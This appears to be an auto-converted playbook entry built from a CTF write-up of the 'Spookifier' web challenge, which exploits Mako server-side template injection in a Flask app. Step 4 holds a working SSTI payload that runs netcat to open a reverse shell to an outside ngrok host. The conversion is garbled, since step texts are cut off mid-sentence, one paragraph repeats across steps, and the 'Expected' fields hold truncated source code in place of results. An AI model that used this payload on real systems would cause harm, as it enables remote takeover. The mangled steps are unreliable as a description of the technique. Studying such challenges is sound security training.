---
id: challenge-spookifier-ddeb1d
name: Spookifier
description: There's a new trend of an application that generates a spooky name for you. Users of that application later discovered that their real names were also magically changed, causing havoc in their life. Could you help bring down this application? Difficulty: Easy Overall difficulty for me: Very easy In this challenge, we can spawn a docker instance and download a file:
category: web
triggers: [spookifier, general, unknown]
tools: [netcat, python, file, docker]
artifacts: [.zip, .png]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-f6051f16b9b4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Spookifier

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-f6051f16b9b4.json` (`TECH-03CE6F4E647A2DEE`)
**Source validation:** `imported`

## When to use

- Spookifier
- general
- Unknown

## Steps

### 1. Background

There's a new trend of an application that generates a spooky name for you. Users of that application later discovered that their real names were also magically changed, causing havoc in their life. Could you help bring down this application? Difficulty: Easy Overall difficulty for me: Very easy In this challenge, we can spawn a docker instance and download a file: Documented artifact: ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Web/Spookifier] └─# unzip web_spookifier.zip Archive: web_spookifier.zip creating: web_spookifier/ creating: web_spookifier/challenge/ inflating: web_spookifier/challenge/run.py creating: web_spookifier/challenge/application/ creating: web_spookifier/challenge/application/static/ creating: web_spookifier/challenge/application/static/images/ inflating: web_spookifier/challenge/application/static/images/vamp.png creating: web_spookifier/challenge/application/static/css/ inflating: web_spookifier/challenge/application/static/css/index.css inflating: web_spookifier/challeng

### 2. Find the flag

In the routes.py, we can see a route in /: Let's break it down! It has a GET parameter called text coverted = spookify() function in util.py Render a index.html template, and output the converted value If no text GET parameter given, then render index.html Hmm... Rendering a template, maybe it's vulnerable to SSTI (Server-Side Template Injection)? Since the coverted variable is using a function from util.py, let's look at that! In this python script, if we supply text GET parameter in /, it'll r

```python
from flask import Blueprint, request
from flask_mako import render_template
from application.util import spookify

web = Blueprint('web', __name__)

@web.route('/')
def index():
    text = request.args.get('text')
    if(text):
        converted = spookify(text)
        return render_template('index.html',output=converted)
    
    return render_template('index.html',output='')
```

**Expected:** from mako.template import Template """ Bunch of sniped fonts are defined in here. """ def generate_render(converted_fonts): result = ''' {0} {1} {2} {3} '''.format(*converted_fonts) return Template(result).render() def change_font(text_list): text_list = [*text_list] current_font = [] all_fonts = [] add_font_to_list = lambda text,font_type : ( [current_font.append(globals()[font_type].get(i, ' ')) for i in text], all_fonts.append(''.join(current_font)), current_font.clear() ) and None add_font_t

### 3. Find the flag (command 2)

In the routes.py, we can see a route in /: Let's break it down! It has a GET parameter called text coverted = spookify() function in util.py Render a index.html template, and output the converted value If no text GET parameter given, then render index.html Hmm... Rendering a template, maybe it's vulnerable to SSTI (Server-Side Template Injection)? Since the coverted variable is using a function from util.py, let's look at that! In this python script, if we supply text GET parameter in /, it'll r

```python
${x}
```

**Expected:** from mako.template import Template """ Bunch of sniped fonts are defined in here. """ def generate_render(converted_fonts): result = ''' {0} {1} {2} {3} '''.format(*converted_fonts) return Template(result).render() def change_font(text_list): text_list = [*text_list] current_font = [] all_fonts = [] add_font_to_list = lambda text,font_type : ( [current_font.append(globals()[font_type].get(i, ' ')) for i in text], all_fonts.append(''.join(current_font)), current_font.clear() ) and None add_font_t

### 4. Find the flag (command 3)

In the routes.py, we can see a route in /: Let's break it down! It has a GET parameter called text coverted = spookify() function in util.py Render a index.html template, and output the converted value If no text GET parameter given, then render index.html Hmm... Rendering a template, maybe it's vulnerable to SSTI (Server-Side Template Injection)? Since the coverted variable is using a function from util.py, let's look at that! In this python script, if we supply text GET parameter in /, it'll r

```python
${self.module.cache.util.os.system("nc 0.tcp.ap.ngrok.io 15113 -e /bin/sh")}
```

**Expected:** from mako.template import Template """ Bunch of sniped fonts are defined in here. """ def generate_render(converted_fonts): result = ''' {0} {1} {2} {3} '''.format(*converted_fonts) return Template(result).render() def change_font(text_list): text_list = [*text_list] current_font = [] all_fonts = [] add_font_to_list = lambda text,font_type : ( [current_font.append(globals()[font_type].get(i, ' ')) for i in text], all_fonts.append(''.join(current_font)), current_font.clear() ) and None add_font_t

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
